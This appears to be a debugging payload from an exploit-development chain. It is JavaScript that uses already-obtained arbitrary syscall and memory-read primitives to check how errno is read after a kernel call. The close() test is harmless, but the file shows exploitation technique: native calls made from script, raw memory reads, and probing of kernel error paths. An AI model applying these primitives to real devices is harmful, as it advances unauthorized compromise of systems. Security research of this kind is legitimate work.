// Finding 1 — measurement sanity check: does our errno read actually work?
//
// bp_errno.js saw expand ret=-1 with errno=0, which the kernel trace says is IMPOSSIBLE
// (every expand failure sets a nonzero errno: 12 aperture-blocked / 16 aperture-exists /
// 22 bad-xp; success returns 0). So either the raw-return read or the errno read is broken.
// This isolates it with a syscall whose errno is KNOWN: close(0x40000000) on a
// never-opened fd must fail EBADF (9). Fully safe (closing an invalid fd is a no-op).
//
//   close_ret = raw wrapper return. -1 => wrapper runs cerror (translates error to -1).
//               9  => wrapper is a RAW syscall stub (returns errno in rax, no cerror).
//   errno     = read32 of __error()'s returned &errno (same method as userland.js:270).
//
// Interpretation:
//   close_ret=-1, errno=9 => cerror + errno-read WORKS. Then expand's errno=0 is a real
//       paradox => expand likely returned 0 (success) and its "-1" slot was an artifact;
//       re-examine expand (re-read raw rax + free).
//   close_ret=-1, errno=0 => cerror but errno-read BROKEN => need another way to get the
//       expand error code (12 vs 16); errno TLS slot mismatch.
//   close_ret=9 (not -1) => RAW wrapper => expand should have shown 12/16, not -1 =>
//       re-examine how expand produced -1.
//
// Swap over payload.js. Fallbacks: bp_errno.js, bp_alloc.js, payload.f12.js.

const SYS_CLOSE = 0x6;
const BAD_FD = 0x40000000;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const bad = poc_syscall(SYS_CLOSE, [BAD_FD]); // LAST syscall -> its errno is what we read
  const errptr = { rax: 0, address: native_context.targets.errno_fn, args: [] }; // __error()
  // slots: 0 getpid, 1 close(ret), 2 __error()->&errno
  st = { close: 1, errptr: 2 };
  return [bad, errptr];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}
function res64(i) {
  const lo = stage_view.getUint32(RESULT_OFF + i * 8, true) >>> 0;
  const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!st) {
    beacon('CKE', 'state missing');
    flush_beacons();
    return;
  }
  const close_ret = res32(st.close);
  const errno_ptr = res64(st.errptr);
  let errno = -1n;
  const canonical = errno_ptr >= 0x800000000n && errno_ptr < 0x900000000n;
  if (canonical) {
    try {
      errno = read64(errno_ptr) & 0xffffffffn;
    } catch (e) {
      beacon('CKE', `errno read threw: ${String((e && e.message) || e).slice(0, 40)}`);
    }
  }
  beacon('CKE', `close_ret=${close_ret} errno_ptr=0x${errno_ptr.toString(16)} canonical=${canonical ? 1 : 0} errno=${errno}`);

  let verdict;
  if (close_ret === -1 && Number(errno) === 9) verdict = 'cerror + errno-read WORK -> expand errno=0 is a paradox; re-examine expand raw/free';
  else if (close_ret === -1 && Number(errno) === 0) verdict = 'cerror but errno-read BROKEN (wrong TLS slot) -> need another path for expand code';
  else if (close_ret === 9) verdict = 'RAW wrapper (rax=errno) -> expand should show 12/16 not -1; re-examine expand';
  else verdict = `unexpected: close_ret=${close_ret} errno=${errno} (expected EBADF 9)`;
  beacon('CKE', `verdict: ${verdict}`);
  flush_beacons();
}
